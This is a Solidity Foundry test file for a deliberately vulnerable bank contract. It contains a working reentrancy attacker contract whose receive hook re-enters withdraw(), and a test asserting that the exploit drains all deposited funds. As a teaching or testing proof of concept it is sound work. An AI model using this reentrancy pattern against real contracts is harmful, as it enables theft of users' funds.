// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {VulnerableBank} from "../src/VulnerableBank.sol";

contract Attacker {
    VulnerableBank public vulnerableBank;

    constructor(VulnerableBank _vulnerableBank) {
        vulnerableBank = _vulnerableBank;
    }

    receive() external payable {
        if (address(vulnerableBank).balance >= msg.value) {
            vulnerableBank.withdraw();
        }
    }

    function attack() external payable {
        vulnerableBank.deposit{value: msg.value}();
        vulnerableBank.withdraw();
    }
}

contract ReentrancyTest is Test {
    Attacker public attacker;
    VulnerableBank vulnerableBank;
    address alice;
    address john;
    address attackerEOA;

    function setUp() public {
        alice = makeAddr("alice");
        john = makeAddr("john");
        vulnerableBank = new VulnerableBank();
        attacker = new Attacker(vulnerableBank);
        attackerEOA = makeAddr("attackerEOA");
        vm.deal(attackerEOA, 1 ether);

        vm.deal(alice, 10 ether);
        vm.deal(john, 10 ether);

        vm.prank(alice);
        vulnerableBank.deposit{value: 5 ether}();
        vm.prank(john);
        vulnerableBank.deposit{value: 5 ether}();
    }

    function test_ReentrancyDrainsBank() public {
        vm.prank(attackerEOA);
        attacker.attack{value: 1 ether}();
        assertEq(address(attacker).balance, 11 ether);
        assertEq(address(vulnerableBank).balance, 0);
        assertEq(vulnerableBank.balanceOf(alice), 5 ether);
    }
}
